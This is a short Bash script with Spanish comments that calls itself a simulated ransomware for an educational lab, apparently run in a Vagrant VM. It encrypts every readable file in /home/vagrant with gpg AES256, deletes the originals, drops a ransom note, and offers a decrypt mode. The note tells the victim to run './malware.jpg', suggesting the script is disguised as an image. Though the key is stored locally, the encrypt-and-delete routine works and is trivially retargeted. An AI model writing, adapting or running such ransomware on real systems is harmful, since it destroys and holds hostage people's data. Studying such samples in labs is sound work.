#!/bin/bash

# Directorio objetivo para encriptar/desencriptar
TARGET_DIR="/home/vagrant"

# Función para encriptar archivos
encrypt_files() {
    # Verifica si el directorio existe
    if [ ! -d "$TARGET_DIR" ]; then
        echo "Error: El directorio $TARGET_DIR no existe."
        exit 1
    fi

    # Genera una contraseña aleatoria
    password=$(head /dev/urandom | tr -dc A-Za-z0-9 | head -c 32)
    echo "$password" > "$TARGET_DIR/thekey.key"
    chmod 600 "$TARGET_DIR/thekey.key"

    # Encuentra archivos en el directorio objetivo, excluyendo los importantes
    find "$TARGET_DIR" -maxdepth 1 -type f -not -name "ransomware.sh" -not -name "thekey.key" -not -name "README.txt" | while read -r file; do
        # Encripta el archivo con gpg
        if [ -r "$file" ] && [ -w "$file" ]; then
            gpg --batch --yes --symmetric --cipher-algo AES256 --passphrase "$password" -o "${file}.gpg" "$file" 2>/dev/null
            if [ $? -eq 0 ]; then
                # Elimina el archivo original tras encriptar
                rm "$file"
                echo "Encriptado: $file"
            else
                echo "Error al encriptar: $file"
            fi
        else
            echo "Sin permisos para: $file"
        fi
    done

    # Crea la nota de rescate en el directorio objetivo
    cat << EOF > "$TARGET_DIR/README.txt"
Tus archivos han sido encriptados por un ransomware simulado.
Esto es solo para un ejercicio educativo en un entorno controlado.
La clave de desencriptación está en 'thekey.key'.
Ejecuta './malware.jpg --decrypt' para desencriptar.
EOF
    echo "Archivos encriptados. Revisa $TARGET_DIR/README.txt para más información."
}

# Función para desencriptar archivos
decrypt_files() {
    # Verifica si el directorio existe
    if [ ! -d "$TARGET_DIR" ]; then
        echo "Error: El directorio $TARGET_DIR no existe."
        exit 1
    fi

    # Verifica si existe la clave
    if [ ! -f "$TARGET_DIR/thekey.key" ]; then
        echo "Error: No se encontró '$TARGET_DIR/thekey.key'."
        exit 1
    fi

    # Lee la contraseña
    password=$(cat "$TARGET_DIR/thekey.key")

    # Encuentra archivos encriptados (.gpg) en el directorio objetivo
    find "$TARGET_DIR" -maxdepth 1 -type f -name "*.gpg" | while read -r file; do
        # Desencripta el archivo
        output_file="${file%.gpg}"
        if [ -w "$(dirname "$file")" ]; then
            gpg --batch --yes --passphrase "$password" -o "$output_file" -d "$file" 2>/dev/null
            if [ $? -eq 0 ]; then
                # Elimina el archivo encriptado tras desencriptar
                rm "$file"
                echo "Desencriptado: $output_file"
            else
                echo "Error al desencriptar: $file"
            fi
        else
            echo "Sin permisos para: $file"
        fi
    done
    echo "Archivos desencriptados exitosamente."
}

# Verifica el argumento
if [ "$1" == "--decrypt" ]; then
    decrypt_files
else
    encrypt_files
fi